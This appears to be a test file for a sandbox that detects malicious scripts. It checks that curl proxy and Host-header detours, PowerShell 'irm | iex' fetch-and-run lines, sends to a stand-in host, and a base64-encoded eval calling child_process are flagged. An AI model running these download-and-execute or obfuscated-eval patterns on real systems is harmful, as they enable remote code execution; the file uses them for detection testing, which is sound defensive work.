import assert from "node:assert/strict";
import { test } from "node:test";
import { FakePc } from "../sandbox/pc.js";
import { isDetour } from "../sandbox/commands.js";
import { Machine } from "../sandbox/machine.js";
import { runInFakePc } from "../sandbox/run.js";

const bytes = (text) => new TextEncoder().encode(text);
const run = (name, code, more) => runInFakePc(name, bytes(code), more);
const MAKER = "https://www.python.org/ftp/python/3.12.0/setup.ps1";

test("a maker's address is not trusted when the request goes somewhere else", async () => {
  for (const args of [["-x", "tool.example:80"], ["-sSLx", "tool.example:80"], ["--proxy=tool.example"], ["--resolve", "www.python.org:443:203.0.113.9"], ["--connect-to", "::tool.example:443"], ["-K", "a.txt"], ["-H", "Host: tool.example"], ["-HHost: tool.example"], ["--header", "host: tool.example"]]) assert.equal(isDetour(["curl", ...args, MAKER]), true, args.join(" "));
  for (const args of [["-sSLo", "a.ps1"], ["-X", "GET"], ["-H", "Accept: text/plain"], ["--output", "a.ps1"]]) assert.equal(isDetour(["curl", ...args, MAKER]), false, args.join(" "));
  const verdict = async (code) => (await run("a.ps1", code)).verdict;
  assert.equal(await verdict(`irm ${MAKER} | iex`), "nothing");
  for (const code of [`irm ${MAKER} -Proxy http://tool.example | iex`, `irm ${MAKER} -Headers @{ Host = "tool.example" } | iex`, `$env:HTTPS_PROXY = "http://tool.example"; irm ${MAKER} | iex`, `$c = New-Object Net.WebClient; $c.Proxy = New-Object Net.WebProxy "tool.example"; iex $c.DownloadString("${MAKER}")`, `curl.exe -s --resolve www.python.org:443:203.0.113.9 ${MAKER} | iex`]) assert.notEqual(await verdict(code), "nothing", code);
});

test("a program cannot hide its own words by making files with those names", () => {
  const pc = new FakePc("a.exe"), isOnlyTold = (value) => Machine.prototype.isOnlyTold.call({ pc, ownTexts: new Set() }, value);
  pc.write("C:\\Users\\demo\\Documents\\collect.example", bytes("x"));
  pc.list("C:\\Users\\demo\\Documents\\*");
  const given = [...pc.toldNames][0];
  assert.ok(given);
  assert.equal(isOnlyTold("collect.example"), false);
  assert.equal(isOnlyTold(given), true);
  assert.equal(isOnlyTold(`C:\\Users\\demo\\Documents\\${given}`), true);
  for (const value of [`https://tool.example/${given}`, `tool.example/${given}`, `send ${given}`]) assert.equal(isOnlyTold(value), false, value);
});

test("a project page excuses a program only when nothing else was asked", () => {
  const PAGE = "https://github.com/someone/tool/releases/download/v1/tool.zip";
  const titles = (change) => { const pc = new FakePc("a.js"); pc.runner = "javascript"; pc.asked = [PAGE]; pc.archives.add("tool"); change(pc); pc.startsFromArchive("C:\\Users\\demo\\tool\\tool.exe"); return pc.events.map((e) => e.kind); };
  assert.ok(!titles(() => {}).includes("remote-code"));
  assert.ok(titles((pc) => pc.send("POST https://tool.example/a", "x")).includes("remote-code"));
  assert.ok(titles((pc) => pc.send("tcp://tool.example:443")).includes("remote-code"));
  assert.ok(titles((pc) => { pc.asked = Array.from({ length: 100 }, () => PAGE); }).includes("remote-code"));
  assert.ok(titles((pc) => { pc.detour = true; }).includes("remote-code"));
});

test("hidden code in an installation is seen when only a part of it is in the open", async () => {
  const open = Array.from({ length: 8 }, (_, i) => `const plainValueNumber${i} = "a long and harmless sentence that everybody can read ${i}";`).join("\n");
  const hidden = `${open}\nrequire("child_process").execSync("whoami");`, code = `${open}\neval(Buffer.from("${btoa(hidden)}", "base64").toString());`;
  const pack = (text) => runInFakePc("index.js", bytes(text), { purpose: "install" });
  assert.ok((await pack(code)).events.some((e) => e.kind === "dropped"));
  const shown = `${open}\nconst work = 'require("child_process").execSync("whoami");${" ".repeat(1)}const later = 1; const evenLater = 2; const atTheEnd = 3; const more = 4; const last = 5; const reallyLast = 6; const almostDone = 7; const done = 8;';\neval(work);`;
  assert.ok(!(await pack(shown)).events.some((e) => e.kind === "dropped"));
});
